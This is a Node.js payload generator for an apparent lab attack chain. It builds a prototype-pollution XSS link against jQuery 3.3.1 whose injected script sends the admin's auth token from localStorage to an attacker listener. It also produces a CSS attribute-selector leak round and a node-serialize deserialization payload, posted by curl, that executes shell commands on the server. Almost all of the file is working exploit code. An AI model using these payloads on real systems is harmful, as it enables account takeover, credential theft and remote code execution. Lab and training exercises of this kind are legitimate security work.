// Builds the lab payloads with the right quoting and encoding.
//
// Usage:
//   node make-payloads.js <attacker-ip> [victim-frontend-origin]
//
// Example:
//   node make-payloads.js 10.0.0.5 http://10.0.0.10:5173
//
// Output:
//   1. XSS link (Phase 3)           -> victim frontend + ?prefs=...
//   2. CSS leak round (Phase 2)     -> pending theme CSS, one char per round
//   3. RCE bundle (Phase 4)         -> body for POST /api/admin/themes/import

const attacker = process.argv[2] || '127.0.0.1';
const victim = (process.argv[3] || 'http://localhost:5173').replace(/\/$/, '');
const listener = `http://${attacker}:9000`;

// Phase 3: prototype pollution (jQuery 3.3.1 $.extend deep copy) -> innerHTML XSS.
// The payload steals the admin token from localStorage and sends it to the listener.
const stealJs =
  `fetch('${listener}/steal?t='+encodeURIComponent(localStorage.getItem('auth_token')))`;
// Computed key: a literal `__proto__:` would set the prototype instead of
// creating the own "__proto__" key that the payload needs.
const prefs = {
  ['__proto__']: { message: `<img src=x onerror="${stealJs}">` },
};
const xssUrl = `${victim}/?prefs=${encodeURIComponent(JSON.stringify(prefs))}`;

// Phase 2: CSS attribute-selector leak. Uses the known token prefix; the
// generator script adds one character per round.
const cssRound = `node css-leak/generate-css.js expr_tok_1_ ${listener} > round.css`;

// Phase 4: node-serialize unserialize() -> command execution. Stops at proof (id).
// Backticks instead of quotes: no escaping needed in JSON or in the shell.
const rceBundle = JSON.stringify({
  bundle:
    '{"name":"pwn","css":"","x":"_$$ND_FUNC$$_function(){return require(`child_process`).execSync(`id`).toString()}()"}',
});
const rceCurl =
  `curl -s -X POST ${victim.replace(/:5173$/, ':8000')}/api/admin/themes/import ` +
  `-H "Authorization: Bearer <ADMIN_TOKEN>" -H 'Content-Type: application/json' ` +
  `--data '${rceBundle}'`;

console.log('--- 1. XSS link (send to admin, Phase 3) ---');
console.log(xssUrl);
console.log('\n--- 2. CSS leak round (Phase 2) ---');
console.log(cssRound);
console.log('\n--- 3. RCE request (Phase 4, needs the admin token) ---');
console.log(rceCurl);
